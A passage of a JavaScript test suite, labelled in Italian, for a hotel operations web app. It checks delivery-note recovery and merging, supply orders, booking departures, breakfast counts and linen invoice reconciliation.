    ok('DDT: quello eliminato davvero sparisce', ids(_qmElencoAssorbi(D, c5, []).fuso), 'b,c,d,e');
    [[D, p1], ['qmbase:' + D, p2]].forEach(function (x) { if (x[1] == null) localStorage.removeItem(x[0]); else localStorage.setItem(x[0], x[1]); });
    var T = function (g, m) { return new Date(2026, m - 1, g, 12).getTime(); };
    var _g = globalThis.ddtNormFornGeneric; if (!_g) globalThis.ddtNormFornGeneric = function (x) { return x; };   // sta in ddt-shared.js
    var R = _ddtDaRecuperare([{ id: '1', fornitore: 'SDM', numero_ddt: '10', totale_ordine: 5, data: '19/11/2025', ts: T(20, 11) }, { id: '2', fornitore: 'SDM', numero_ddt: '10', totale_ordine: 5, data: '19/11/2026', ts: T(20, 11) }, { id: '3', fornitore: 'MARR', numero_ddt: '7', totale_ordine: 9, data: '06/11/2026', ts: T(7, 11) }, { id: '4', fornitore: 'MARR', numero_ddt: '8', totale_ordine: 1, data: '01/12/2026', ts: T(2, 12) }], [{ id: '4', fornitore: 'MARR', numero_ddt: '8' }]);
    if (!_g) delete globalThis.ddtNormFornGeneric;
    ok('recupero DDT: solo i mancanti, il doppione una volta con la data giusta', R.manca.map(function (d) { return d.id; }).join() + ' ' + R.doppi, '3,2 1');
    ok('recupero DDT: prima legge il cloud, poi chiede conferma, poi salva solo gli spuntati', /_qmCloudLeggi\(DDT_KEY\)[^]*if\(!c\.ok\)[^]*cqConferma\([^]*input\[data-ddt\]:checked[^]*ddtSave\(ddtGet\(\)\.concat\(presi\)/.test(String(ddtRecuperaFile)) && /multiple=true/.test(String(ddtRecupera)), true);
    var U = _ddtUnisciBackup([{ giorno: '2026-11-26', ddt: [{ id: 'x', v: 2 }] }, { giorno: '2026-11-21', ddt: [{ id: 'x', v: 1 }, { id: 'y', v: 1 }] }]);
    ok('recupero DDT: più backup insieme, vale la copia più recente e si dice fino a quando c\'era', U.ddt.map(function (d) { return d.id + d.v + U.visti[d.id]; }).sort().join(), 'x22026-11-26,y12026-11-21');
  })();

  // I salvataggi di Compass passano tutti dalla fusione.
  ok('DDT: fusione',                                /_qmElencoSalva\(DDT_KEY/.test(String(ddtSave)), true);
  ok('ordini: fusione',                             /_qmElencoSalva\(ORD_KEY/.test(String(invOrdersSave)), true);
  ok('rettifica inventario: fusione',               /_qmElencoSalva\('qm_inv_moves_'/.test(String(invEditQty)), true);
  ok('spunta recensione: fusione',                  /_qmElencoSalva\('qm_rev_sent'/.test(String(revMarkSent)), true);
})();

sez('Ordini: la maschera mostra il catalogo aggiornato del solo hotel scelto');
(function () {
  var pSA = localStorage.getItem('qm_inv_catalog_sa'), pAR = localStorage.getItem('qm_inv_catalog_ar');
  try {
    localStorage.setItem('qm_inv_catalog_sa', JSON.stringify({ x1: { name: 'Sapone Prova Nuovo', unit: 'flacone' } }));
    localStorage.setItem('qm_inv_catalog_ar', JSON.stringify({ x1: { name: 'Sapone Prova Vecchio', unit: 'Flacone' }, x2: { name: 'Solo Galleria', unit: 'pz' } }));
    var sa = _invOrdOpzioni('sa'), ar = _invOrdOpzioni('ar');
    ok('SoulArt: nome aggiornato',                   /Sapone Prova Nuovo/.test(sa), true);
    ok('SoulArt: niente prodotti dell\'altro hotel', /Vecchio|Solo Galleria/.test(sa), false);
    ok('Art Resort: il suo catalogo',                /Solo Galleria/.test(ar), true);
    var pMv = localStorage.getItem('qm_inv_moves_sa');
    try {
      localStorage.setItem('qm_inv_moves_sa', JSON.stringify([{ barcode: 'x1', type: 'init', qty: 7, ts: 1 }, { barcode: 'x1', type: 'out', qty: 2, ts: 2 }]));
      ok('ogni prodotto porta la sua giacenza',      /data-stock="5">Sapone Prova Nuovo \(flacone\)</.test(_invOrdOpzioni('sa')), true);
      var html = _invPickRighe([{ v: 'x1', t: 'Sapone Prova Nuovo (flacone)', n: '5' }], 'x1');
      ok('la lista mostra lo stock in colonna a destra', /<span class="inv-pick-nome">Sapone Prova Nuovo \(flacone\)<\/span><span class="inv-pick-num">5<\/span>/.test(html), true);
      ok('intestazione Prodotto · Stock',             /inv-pick-testa"><span>Prodotto<\/span><span>Stock<\/span>/.test(html), true);
      ok('la riga scelta si vede',                     /inv-pick-row on" data-v="x1"/.test(html), true);
      ok('salvando, prodotti in ordine alfabetico',   _invOrdAlfa([{ name: 'Lavamani' }, { name: 'bicchieri' }, { name: 'Candeggina' }]).map(function (x) { return x.name; }).join(','), 'bicchieri,Candeggina,Lavamani');
      ok('il nuovo ordine si salva ordinato',          /items:_invOrdAlfa\(_invOrdersDraft\)/.test(String(invOrdersSubmit)), true);
      ok('la modifica si salva ordinata',              /o\.items=_invOrdAlfa\(_invEditDraft\)/.test(String(invOrdersEditSave)), true);
      var h2 = _invPickRighe([{ v: 'x1', t: 'Lavamani (Tanica)', n: '2', gia: '3 Tanica', ult: '1 Tanica il 20/11' }], '');
      ok('segnala se è già nell\'ordine',             /inv-pick-row gia"[\s\S]*Già nell'ordine · 3 Tanica/.test(h2), true);
      ok('mostra l\'ultimo ordine',                   /Ultimo ordine: 1 Tanica il 20\/11/.test(h2), true);
      var ordP = [{ id: 'a', wh: 'sa', date: '02/11/2026', status: 'ricevuto', items: [{ barcode: 'x1', qty: 4, unit: 'Tanica' }] },
                  { id: 'b', wh: 'sa', date: '20/11/2026', status: 'ricevuto', items: [{ barcode: 'x1', qty: 6, unit: 'Tanica' }] },
                  { id: 'c', wh: 'sa', date: '25/11/2026', status: 'annullato', items: [{ barcode: 'x1', qty: 9, unit: 'Tanica' }] },
                  { id: 'd', wh: 'sa', date: '11/12/2026', status: 'ordinato', items: [{ barcode: 'x1', qty: 2, unit: 'Tanica' }] },
                  { id: 'e', wh: 'ar', date: '30/11/2026', status: 'ricevuto', items: [{ barcode: 'x1', qty: 7, unit: 'Tanica' }] }];
      ok('ultimo ordine: il più recente, annullati e altro hotel esclusi', _invOrdUltimo('sa', null, ordP).x1.qty, 2);
      ok('ultimo ordine: non conta quello che si modifica', _invOrdUltimo('sa', 'd', ordP).x1.qty + ' ' + _invOrdUltimo('sa', 'd', ordP).x1.data, '6 20/11');
      ok('la lista si monta anche nella Modifica ordine', /_invPickMonta\(document\.getElementById\('inv-edit-prod'\)\)/.test(String(invOrdersEditOrder)), true);
    } finally { if (pMv === null) localStorage.removeItem('qm_inv_moves_sa'); else localStorage.setItem('qm_inv_moves_sa', pMv); }
    ok('si rilegge all\'apertura',                   /invOrdersRefreshProd\(/.test(String(invOrdersOpenModal)), true);
    ok('cambiando hotel si rilegge',                 /invOrdWh" onchange="invOrdersRefreshProd\(\)/.test(_invOrdersModalHTML({})), true);
  } finally {
    if (pSA === null) localStorage.removeItem('qm_inv_catalog_sa'); else localStorage.setItem('qm_inv_catalog_sa', pSA);
    if (pAR === null) localStorage.removeItem('qm_inv_catalog_ar'); else localStorage.setItem('qm_inv_catalog_ar', pAR);
  }
})();

sez('Overview: dopo un caricamento si ridisegna tutta, senza Cmd+R');
ok('ogni caricamento avvisa l\'Overview',          /_ovDopoUpload\(\)/.test(String(setUploadTs)), true);
ok('ridisegna anche il giorno del Piano',           /pianoNavRender\(/.test(String(ovAggiornaTutto)), true);
ok('e il riquadro Booking',                         /bkfBookingRender\(\)/.test(String(ovAggiornaTutto)), true);
ok('senza riportare il turno a oggi',               /loadWeekData/.test(String(ovAggiornaTutto)), false);
ok('il giro automatico usa lo stesso ridisegno',    /ovAggiornaTutto\(\)/.test(String(_qmRidisegnaVista)), true);
ok('il campo file non blocca il ridisegno',         /type!=='file'/.test(String(_ovDopoUpload)), true);

sez('Consumo Biancheria: si vedono anche i consumi di piu\' di due settimane fa');
(function(){
  var prima=_bia,ph=_biaHotel,pt=_biaConsumiTutti;
  _bia={consumi:[],giri:[]};_biaHotel='sa';
  for(var i=1;i<=20;i++)_bia.consumi.push({id:'c'+i,hotel:'sa',data:(i<10?'0':'')+i+'/08/2026',q:_biaVuote()});
  var box={innerHTML:''},vero=document.getElementById;
  document.getElementById=function(id){return id==='bia-content'?box:null;};
  var conta=function(){return (box.innerHTML.match(/biaEliminaConsumo\(/g)||[]).length;};
  try{
    _biaUltimiAperti=false;_biaConsumiTutti=false;biaRender();
    ok('di norma il riquadro e\' chiuso',            conta(),0);
    ok('e si apre dal pulsante nei consumi giornalieri', /biaToggleUltimi\(\)/.test(box.innerHTML),true);
    _biaUltimiAperti=true;biaRender();
    ok('di norma gli ultimi 14',                     conta(),14);
    ok('e il pulsante per vederli tutti',            /Mostra tutti \(20\)/.test(box.innerHTML),true);
    _biaConsumiTutti=true;biaRender();
    ok('col pulsante: tutti e 20',                   conta(),20);
    ok('divisi per mese',                            /Agosto 2026/.test(box.innerHTML),true);
  }finally{document.getElementById=vero;_bia=prima;_biaHotel=ph;_biaConsumiTutti=pt;_biaUltimiAperti=false;}
})();

sez('Prenotazioni: un caricamento dopo i check-out non perde le partenze di oggi');
(function(){
  var R=function(cod,osp,cam,arr,par){return{codice:cod,ospite:osp,camera:cam,arrivo:arr,partenza:par,pax:2,tratt:'BB',struttura:'SA',alloggio:cam,stato:'Confermata',origine:'Booking.com'};};
  var oggi='2026-09-24';
  var mattina=[R('A1','Rossi Anna','Art 5','2026-09-21',oggi),R('B2','Neri Luca','Art 7','2026-09-22','2026-09-26'),R('C3','Blu Sara','Art 9',oggi,'2026-09-27')];
  // Pomeriggio: Rossi ha fatto check-out e non e' piu' nel PDF "Presenti".
  var pomeriggio=[mattina[1],mattina[2]];
  var r=_prenRecuperaPartenze(pomeriggio,{righe:mattina},oggi);
  ok('la partenza in check-out torna dentro',       r.recuperate.length,1);
  var ad=_prenArriviData(r.pren,oggi);
  ok('e compare fra le partenze di oggi',           ad.partenze.map(function(x){return x.ospite;}).join(','),'Rossi Anna');
  var bd=_prenBkfData(r.pren);
  var g=bd.data.filter(function(d){return d.data==='24/09/2026';})[0];
  ok('le colazioni di oggi la contano ancora',      g&&g.colTot,4);
  // Un solo caricamento, fatto ieri sera: le partenze di oggi c'erano come fermate.
  var ieri=[R('A1','Rossi Anna','Art 5','2026-09-21',oggi)];
  ok('basta anche il caricamento di ieri',          _prenRecuperaPartenze(pomeriggio,{righe:ieri},oggi).recuperate.length,1);
  // Chi e' ancora nel PDF non si duplica, anche spostato di camera.
  var spostata=[R('A1','Rossi Anna','Art 6','2026-09-21',oggi),mattina[1],mattina[2]];
  ok('nessun doppione se la prenotazione c\'e\'',   _prenRecuperaPartenze(spostata,{righe:mattina},oggi).recuperate.length,0);
  // Soggiorno prolungato: stesso codice, nuova partenza. Non e' una partenza di oggi.
  var prolungata=[R('A1','Rossi Anna','Art 5','2026-09-21','2026-09-25'),mattina[1],mattina[2]];
  ok('prolungamento: non si reinventa la partenza', _prenRecuperaPartenze(prolungata,{righe:mattina},oggi).recuperate.length,0);
  // Senza codice si riconosce da nome, camera e arrivo.
  var senza=[R('','Rossi Anna','Art 5','2026-09-21',oggi)];
  ok('senza codice: riconosciuta da nome e camera', _prenRecuperaPartenze([R('','Rossi Anna','Art 5','2026-09-21',oggi)],{righe:senza},oggi).recuperate.length,0);
  // Un file che non riguarda oggi (export della settimana prossima) non tocca niente.
  var futuro=[R('Z9','Gialli Po','Art 2','2026-10-01','2026-10-03')];
  ok('file di altri giorni: nessun recupero',       _prenRecuperaPartenze(futuro,{righe:mattina},oggi).recuperate.length,0);
  ok('senza caricamento precedente: nessun errore', _prenRecuperaPartenze(pomeriggio,null,oggi).recuperate.length,0);
})();

sez('Prenotazioni: un file che parte da dopodomani non riscrive le colazioni di oggi');
(function(){
  // 07/12/2026: caricato domenica sera un file senza le partenze del lunedi'. Le partenze di
  // oggi tornavano col recupero, e la domenica si ricalcolava senza chi partiva lunedi':
  // 43 colazioni invece di 64. Nomi inventati.
  var R=function(cod,osp,cam,arr,par,pax){return{codice:cod,ospite:osp,camera:cam,arrivo:arr,partenza:par,pax:pax||2,tratt:'BB',struttura:'SA',alloggio:cam,stato:'Valido',origine:'Booking.com'};};
  var oggi='2026-12-06';
  var prima=[R('P1','Verdi Ugo','Art 3','2026-12-04',oggi),        // parte oggi
             R('P2','Gialli Ada','Art 8','2026-12-05','2026-12-07'),// parte domani: in casa stanotte
             R('P3','Rosa Ivo','Art 9','2026-12-05','2026-12-08')];
  // Il file della sera: nessuna partenza del 07, Verdi gia' uscito.
  var sera=[prima[2],R('P4','Viola Eva','Art 8','2026-12-07','2026-12-09'),R('P5','Bruni Lia','Art 4','2026-12-09','2026-12-10')];
  var dal=_prenPrimoGiornoCompleto(sera,oggi);
  ok('la prima partenza vera e\' dopodomani',          dal,'2026-12-08');
  var r=_prenRecuperaPartenze(sera,{righe:prima},oggi);
  var sg=_prenSoloGiorniCompleti(_prenBkfData(r.pren).data,dal);
  ok('oggi e domani non si riscrivono',                sg.saltati.join(','),'Dom 06/12,Lun 07/12');
  ok('dall\'08 in poi si', sg.tenuti.map(function(d){return d.data;})[0],'08/12/2026');
  // Prima della correzione il 06 si scriveva con 2 colazioni invece di 6.
  ok('nessun giorno con i conti a meta\'',              sg.tenuti.filter(function(d){return d.data==='06/12/2026';}).length,0);
  // Dopo i check-out, file "da oggi": la prima partenza vera e' domani e oggi resta buono
  // (le partenze di oggi le rimette il recupero).
  ok('file da oggi dopo i check-out: oggi vale',       _prenPrimoGiornoCompleto([prima[1],prima[2]],oggi),oggi);
  ok('file con le partenze di oggi: oggi vale',        _prenPrimoGiornoCompleto(prima,oggi),oggi);
  ok('file che parte da giorni fa: tutti i giorni',    _prenPrimoGiornoCompleto([R('X','Neri','Art 1','2026-12-01','2026-12-04')].concat(prima),oggi),'2026-12-04');
  // L'ultimo caricamento salvato tiene chi parte il 07, che il file non ha: domattina serve.
  var salvato=null,ls=localStorage.setItem;
  localStorage.setItem=function(k,v){if(k===PREN_ULTIMO_KEY)salvato=JSON.parse(v);};
  try{_prenSalvaUltimo(r.pren,oggi,{righe:prima},dal);}finally{localStorage.setItem=ls;}
  ok('chi parte domani resta nell\'ultimo caricamento', !!(salvato&&salvato.righe.some(function(x){return x.codice==='P2';})),true);
})();

sez('Colazioni: il Report pasti del PMS corregge l\'archivio dei giorni passati');
(function(){
  // 07/12/2026: archivio del 06/12 a 43, Report pasti 64. Riga com'e' nel PDF vero.
  var linee=['Data No colazione Colazione Pranzo Cena',
             'Dom 06/12/2026 3 (2 a + 1 b) 64 (61 a + 3 b) 0 0',
             'Lun 07/12/2026 3 (3 a + 0 b) 57 (57 a + 0 b) 0 0',
             'Mar 08/12/2026 3 (3 a + 0 b) 68 (68 a + 0 b) 0 0'];
  var pas=_bsheetPassati(linee,'2026-12-07');
  ok('prende solo i giorni passati, oggi compreso',   pas.map(function(p){return p.iso;}).join(','),'2026-12-06,2026-12-07');
  ok('colazioni e room only al posto giusto',         pas[0].bb+'/'+pas[0].ro,'64/3');
  var hist={'2026-12-05':{bb:58,ro:0},'2026-12-06':{bb:43,ro:3}};
  var serie=[{data:'06/12/2026',adulti:43,bambini:0,noCol:3},{data:'07/12/2026',adulti:36,bambini:0,noCol:3}];
  var c=_bkfApplicaPms(hist,serie,pas,1);
  ok('archivio corretto',                             hist['2026-12-06'].bb,64);
  ok('e segnato come dato del PMS',                   hist['2026-12-06'].pms,true);
  ok('gli altri giorni non si toccano',               hist['2026-12-05'].bb,58);
  ok('anche l\'app Breakfast vede il numero giusto',  serie[0].adulti+serie[0].bambini,64);
  ok('il messaggio dice da quanto a quanto',          c[0].prima+'>'+c[0].dopo,'43>64');
  ok('ricaricato uguale: nessun cambio',              _bkfApplicaPms(hist,serie,pas,2).length,0);
  // Un giorno corretto dal PMS non lo riscrivono i calcoli dal file Prenotazioni, ne' in
  // Compass ne' nell'app Breakfast.
  ok('Compass non riscrive un giorno del PMS',        /hist\[key\]&&hist\[key\]\.pms\)return/.test(String(bkfSaveMonthlyHistory)),true);
  ok('l\'app Breakfast neppure',                      /_bkfHistory\[key\]&&_bkfHistory\[key\]\.pms\)return/.test(leggi('breakfast.html')),true);
})();

sez('Upload Center: il contatore conta le caselle che si usano davvero');
ok('conta la casella Prenotazioni',               _ucVisibile('pren'), true);
ok('non le caselle nascoste Arrivi e Report pasti', _ucVisibile('arrivi')||_ucVisibile('bkf'), false);
ok('ne' + "'" + ' i report pulizie ricavati dal Piano',  _ucVisibile('pul'), false);
ok('Turno e Piano restano',                        _ucVisibile('turno')&&_ucVisibile('piano'), true);
ok('Prenotazioni diventa ambra/rossa quando e\' vecchia', TS_TO_UC.prenTs, 'uc-pren-sub');

sez('Consumo Biancheria: totali del mese per incrociare la fattura');
(function(){
  var prima=_bia,ph=_biaHotel,pm=_biaMeseSel;
  var Q=function(o){var q=_biaVuote();for(var k in o)q[k]=o[k];return q;};
  _bia={consumi:[
    {id:'k1',hotel:'sa',data:'29/08/2026',q:Q({Federa:5})},
    {id:'k2',hotel:'sa',data:'01/09/2026',q:Q({Federa:7,'Telo doccia':3})},
    {id:'k3',hotel:'bh',data:'01/09/2026',q:Q({Federa:99})}],
    giri:[
    {id:'g1',hotel:'sa',data:'29/08/2026',consegnato:Q({Federa:10}),ricevuto:Q({Federa:9})},
    {id:'g2',hotel:'sa',data:'01/09/2026',consegnato:Q({Federa:5}),ricevuto:Q({Federa:10})},
    {id:'g3',hotel:'sa',data:'03/09/2026',consegnato:Q({Federa:7,'Telo doccia':3}),ricevuto:_biaVuote()},
    {id:'g4',hotel:'bh',data:'03/09/2026',consegnato:Q({Federa:50}),ricevuto:Q({Federa:40})},
    {id:'g5',hotel:'bh',data:'29/08/2026',consegnato:Q({Federa:30}),ricevuto:Q({Federa:30})}]};
  var m=_biaMese('sa','2026-09');
  ok('settembre: dati a Raimondo, per tipologia',   m.dati.Federa+'/'+m.dati['Telo doccia'],'12/3');
  ok('portati: solo le consegne registrate',        m.portati.Federa,10);
  ok('la consegna senza dato e\' dichiarata',       m.nonReg.join(','),'03/09/2026');
  ok('consumi del mese dai fogli camera',           m.consumi.Federa,7);
  ok('agosto resta separato',                       _biaMese('sa','2026-08').dati.Federa,10);
  ok('il Boutique non entra nel SoulArt',           _biaMese('bh','2026-09').dati.Federa,50);
  ok('mesi disponibili, dal piu\' recente',         _biaMesiDisponibili('sa').join(','),'2026-09,2026-08');
  // 27/11/2026: col limite vero (dal 05/09) agosto non compare piu' nel Riscontro fatturazioni.
  var _sp=BIA_INIZIO_MINIMO,_spH=BIA_INIZIO_MINIMO_H;BIA_INIZIO_MINIMO=_BIA_MIN_VERO;BIA_INIZIO_MINIMO_H=_BIA_MIN_H_VERO;
  try{
    ok('riscontro: agosto tolto per il SoulArt',     _biaMesiDisponibili('sa').join(','),'2026-09');
    ok('riscontro: agosto tolto per il Boutique',    _biaMesiDisponibili('bh').join(','),'2026-09');
  }finally{BIA_INIZIO_MINIMO=_sp;BIA_INIZIO_MINIMO_H=_spH;}
  var box={innerHTML:''},vero=document.getElementById;
  var boxC={innerHTML:''},boxF={innerHTML:''};
  document.getElementById=function(id){return id==='bia-content'?box:id==='biac-content'?boxC:id==='biaf-content'?boxF:null;};
  try{_biaHotel='sa';_biaMeseSel='';biaRender();}finally{document.getElementById=vero;}
  // 16/11/2026: il riquadro sta nella voce «Conteggio Biancheria», non piu' in Consumo Biancheria.
  ok('Riscontro fatturazioni non e\' piu\' in Consumo Biancheria', /Riscontro fatturazioni/.test(box.innerHTML), false);
  // 13/12/2026: da Conteggi passa alla voce «Fatturazione».
  ok('Riscontro fatturazioni non e\' piu\' in Conteggi', /Riscontro fatturazioni/.test(boxC.innerHTML), false);
  box=boxF;
  ok('il riquadro compare, sul mese piu\' recente', /Riscontro fatturazioni/.test(box.innerHTML)&&/<option value="2026-09" selected>/.test(box.innerHTML),true);
  // Fattura LANA.POLI inserita a mano: differenze e importo.
  _bia.fatture={'sa|2026-09':{q:{Federa:20,'Telo doccia':''}}};
  ok('nomi della fattura accanto ai nostri',      /Ospiti Spugna/.test(_biaTabellaMese(m,true,'sa')),true);
  ok('fattura − portati: +10 federe',             _biaDiffFatt(20,m.portati.Federa),'+10');
  ok('casella vuota: nessuna differenza',          _biaDiffFatt('',3),'');
  ok('importo: 20 federe a 0,32',                 _biaEuro(_biaImporto(_biaFatturaDi('sa','2026-09'))),'€ 6,40');
  ok('la fattura del SoulArt non vale per il Boutique', _biaFatturaDi('bh','2026-09'),null);
  // 27/11/2026: la fattura del 03/11 riguarda ottobre — detto sotto il riscontro, schermo e stampa.
  // 27/11/2026: il menu va per mese della fattura; «Fattura Ottobre 2026» mostra le consegne di settembre.
  ok('fattura: il mese dopo, anche a dicembre', _biaMeseDopo('2026-09')+' '+_biaMeseDopo('2026-12'), '2026-10 2027-01');
  ok('nota fattura: la fattura di ottobre riporta i consumi di settembre', /^Fattura LANA\.POLI di Ottobre 2026: riporta i consumi di settembre 2026\. In questa scheda vedi quindi i consumi di settembre 2026/.test(_biaNotaFattura('2026-09')), true);
  ok('menu: la voce si chiama come la fattura', /<option value="2026-09" selected>Fattura Ottobre 2026<\/option>/.test(box.innerHTML), true);
  // 27/11/2026: la nota sta in cima, sotto il titolo «Riscontro fatturazioni», prima della tabella.
  ok('nota fattura: sotto il titolo, prima della tabella', (function(h){var r=h.indexOf('Riscontro fatturazioni'),n=h.indexOf('Fattura LANA.POLI di Ottobre 2026');return r>=0&&n>r&&n<h.indexOf('<table',r);})(box.innerHTML), true);
  ok('nota fattura: non ripetuta in fondo', _biaNoteMese(m).join(' ').indexOf('Fattura LANA.POLI')<0, true);
  ok('colonna «Fattura − dati» tolta, resta «Fattura − portati»', /Fattura − dati/.test(_biaTabellaMese(m,false,'sa')+_biaTabellaMese(m,true,'sa'))+' '+/Fattura − portati/.test(_biaTabellaMese(m,false,'sa')), 'false true');
  ok('nessun aggiornamento per la colonna tolta', /bia-fd/.test(String(biaSetFattura)+_biaTabellaMese(m,false,'sa')), false);
  ok('niente piu\' colonna consumi',              /Consumi fogli camera/.test(_biaTabellaMese(m,false,'sa')),false);
  _bia=prima;_biaHotel=ph;_biaMeseSel=pm;
})();

sez('Biancheria: lo sporco che esce non si scrive piu\' a mano');
(function(){
  var prima=_bia,ph=_biaHotel,vero=document.getElementById;
  var Q=function(o){var q=_biaVuote();for(var k in o)q[k]=o[k];return q;};
  _biaHotel='sa';
  _bia={consumi:[{id:'c1',hotel:'sa',data:'22/09/2026',q:Q({Federa:30})},{id:'c2',hotel:'sa',data:'23/09/2026',q:Q({Federa:12})}],
        giri:[{id:'g0',hotel:'sa',data:'22/09/2026',consegnato:Q({Federa:9}),ricevuto:Q({Federa:9})}]};
  document.getElementById=function(id){
    if(id==='bia-giro-data')return{value:'2026-09-24'};
    if(/^bia-r-/.test(id))return{value:'5'};
    return null;
  };
  try{biaRegistraGiro();}finally{document.getElementById=vero;}
  var g=_bia.giri.filter(function(x){return x.data==='24/09/2026';})[0];
  ok('registrando, lo sporco e\' la somma dei consumi', g&&g.consegnato.Federa, 42);
  ok('e combacia con daiConsumi (niente avviso)',       g&&_biaScostamento(g), null);
  ok('la tabella non ha piu\' la colonna',              /Tot pezzi da dargli/.test(String(biaRender)), false);
  _bia=prima;_biaHotel=ph;
})();

sez('Biancheria: data di inizio del conteggio, e il saldo dice da che parte sta');
(function(){
  var prima=_bia,ph=_biaHotel,ps=_biaStoHotel;
  var Q=function(n){var q=_biaVuote();q.Federa=n;return q;};
  _biaHotel='sa';_biaStoHotel='sa';
  // Avvio: la prima consegna confrontabile risulta +100 (biancheria ritirata prima delle
  // registrazioni), poi il ritmo vero: -5 e -3.
  _bia={consumi:[],giri:[
    {id:'a',hotel:'sa',data:'01/09/2026',consegnato:Q(50),ricevuto:Q(10)},
    {id:'b',hotel:'sa',data:'03/09/2026',consegnato:Q(60),ricevuto:Q(150)},
    {id:'c',hotel:'sa',data:'05/09/2026',consegnato:Q(40),ricevuto:Q(55)},
    {id:'d',hotel:'sa',data:'08/09/2026',consegnato:Q(30),ricevuto:Q(37)}]};
  ok('senza data di inizio conta tutto',            _biaTot(_biaSaldo('sa')), 100-5-3);
  _bia.inizio={sa:'05/09/2026'};
  ok('dal 05/09: resta il ritmo vero',              _biaTot(_biaSaldo('sa')), -8);
  ok('il riepilogo dice lo stesso',                 _biaRiepilogoPortato('sa').saldo, -8);
  ok('e dichiara quante sono fuori',                _biaRiepilogoPortato('sa').primaInizio, 2);
  ok('il report per la direzione pure',             _biaAndamento('sa').slice(-1)[0].cumulato, -8);
  ok('il dettaglio per tipologia pure',             _biaTotPerVoce('sa').filter(function(r){return r.voce==='Federa';})[0].delta, -8);
  ok('lo storico del mese pure',                    _biaStorico('sa','2026-09').saldo, -8);
  ok('la consegna esclusa lo dice',                 _biaEsitoConsegna(_biaRigaGiro(_bia.giri[1])).txt, "Prima dell'inizio del conteggio");
  ok('un\'altra struttura non e\' toccata',         _biaInizioTxt('bh'), BIA_INIZIO_MINIMO);   // dal 12/11/2026 il minimo, non null
  _bia.inizio={sa:''};
  ok('svuotata: si torna a contare tutto',          _biaTot(_biaSaldo('sa')), 92);
  // Il saldo dice da che parte sta: in piu' non e' "non rientrati".
  _bia.inizio={};
  var box={innerHTML:''},vero=document.getElementById;
  document.getElementById=function(id){return id==='bia-content'?box:null;};
  // Il vecchio saldo resta per Boutique e Galleria: qui si prova con il conteggio a scorrere spento.
  var cs=BIA_CONTA_HOTELS.sa;delete BIA_CONTA_HOTELS.sa;
  try{_biaStoSaldo=true;_biaStoMese='2026-09';biaRender();}finally{document.getElementById=vero;_biaStoSaldo=false;BIA_CONTA_HOTELS.sa=cs;}
  ok('saldo positivo: "Rientrati in più"',          /Rientrati in più/.test(box.innerHTML)&&!/Pezzi non rientrati —/.test(box.innerHTML), true);
  _bia=prima;_biaHotel=ph;_biaStoHotel=ps;_biaStoMese='';
})();

sez('Fusione: vince la versione modificata piu\' di recente, non sempre la propria');
(function(){
  // Caso reale 24/09/2026: la Galleria corregge 620 → 20, il PC di casa ha la copia vecchia.
  var vecchia={id:'g1',ricevuto:{viso:620},ts:1000}, corretta={id:'g1',ricevuto:{viso:20},ts:2000};
  ok('la correzione fatta altrove arriva',          _qmUnisciRecord([corretta],[vecchia])[0].ricevuto.viso, 20);
  ok('la correzione fatta qui resta',               _qmUnisciRecord([vecchia],[corretta])[0].ricevuto.viso, 20);
  ok('senza orario vince ancora il locale',         _qmUnisciRecord([{id:'x',v:1}],[{id:'x',v:2}])[0].v, 2);
  ok('a parita\' di orario vince il locale',        _qmUnisciRecord([{id:'x',v:1,ts:5}],[{id:'x',v:2,ts:5}])[0].v, 2);
  // Le chiusure (ritiroId) restano: una consegna chiusa non si riapre perche' l'altra copia e' piu' recente.
  ok('la chiusura resta anche se vince il remoto',  _qmUnisciRecord([{id:'r',ts:9}],[{id:'r',ritiroId:'R1',ts:1}])[0].ritiroId, 'R1');
  ok('salvare i consumi aggiorna l\'orario',        /esistente\.ts=Date\.now\(\)/.test(String(biaSalvaConsumi)), true);
})();
sez('Biancheria: lo storico segue la struttura della pagina');
(function(){
  var ph=_biaHotel,vero=document.getElementById,box={innerHTML:''};
  document.getElementById=function(id){return id==='bia-content'?box:null;};
  try{_biaHotel='sa';_biaStoHotel='bh';biaRender();}finally{document.getElementById=vero;}
  ok('lo storico mostra la struttura scelta in alto', _biaStoHotel, 'sa');
  document.getElementById=function(id){return id==='bia-content'?box:null;};
  try{biaStoSetHotel('bh');}finally{document.getElementById=vero;}
  ok('e cambiarla dallo storico cambia la pagina',    _biaHotel, 'bh');
  _biaHotel=ph;
})();

sez('Biancheria: il promemoria della distinta legge il cloud');
ok('il promemoria chiede le distinte al cloud',      /_biaPromemoriaDalCloud\(\)/.test(String(biaRenderPromemoria)), true);
ok('al massimo ogni 5 minuti, e solo la vigilia',    /300000/.test(String(_biaPromemoriaDalCloud))&&/_biaVigiliaGiro/.test(String(_biaPromemoriaDalCloud)), true);
ok('«Cosa fare oggi»: la voce rossa della distinta solo alla vigilia (03/12/2026)', /vigilia&&blocchi\.length&&!stampata/.test(String(_biaTesta)), true);
ok('testata: col conteggio a scorrere niente «dall\'inizio del conteggio» ma i pezzi da Raimondo (03/12/2026)', /_biaContaSi\(_biaHotel\)\?\(\(\)=>\{[\s\S]*Pezzi da Raimondo[\s\S]*:passo\(mancanti,'Pezzi non rientrati'/.test(String(_biaTesta)), true);
ok('cloud e memoria locale si uniscono',            /Object\.assign\(\{\},_biaDist,/.test(String(_biaDistCarica)), true);

sez('Storico del pulito: i pezzi in piu\' compensano quelli mancanti');
// 26/09/2026: "mancano 185 pezzi, ma hai considerato i pezzi in piu'?". Il conto era gia'
// al netto; ora il riquadro mostra anche il passaggio (mancanti − in piu' = saldo).
(function () {
  var vG = _biaGiri, vR = _biaRigaGiro;
  _biaGiri = function () { return [{ data: '01/09/2026' }, { data: '03/09/2026' }, { data: '05/09/2026' }]; };
  var val = { '01/09/2026': [100, 100], '03/09/2026': [66, 0], '05/09/2026': [0, 20] };
  _biaRigaGiro = function (g) { var v = val[g.data]; return { data: g.data, registrato: true, dovuto: 200 + v[0], portato: 200 + v[1] }; };
  try {
    var st = _biaStorico('sa', '2026-09');
    ok('storico: pezzi mancanti sommati',  st.meno, 66);
    ok('storico: pezzi in piu\' sommati',  st.piu, 20);
    ok('storico: saldo al netto',          st.saldo, -46);
    ok('la riga mostra il passaggio', _biaStoCompensa(st).replace(/<[^>]+>/g, ''), 'Nelle consegne: 66 pezzi mancanti − 20 in più = 46 mancanti');
  } finally { _biaGiri = vG; _biaRigaGiro = vR; }
  ok('senza pezzi in piu\' niente riga', _biaStoCompensa({ meno: 5, piu: 0, saldo: -5 }), '');
  ok('saldo positivo: dice "in piu\'"', _biaStoCompensa({ meno: 5, piu: 8, saldo: 3 }).replace(/<[^>]+>/g, ''), 'Nelle consegne: 5 pezzi mancanti − 8 in più = 3 in più');
})();

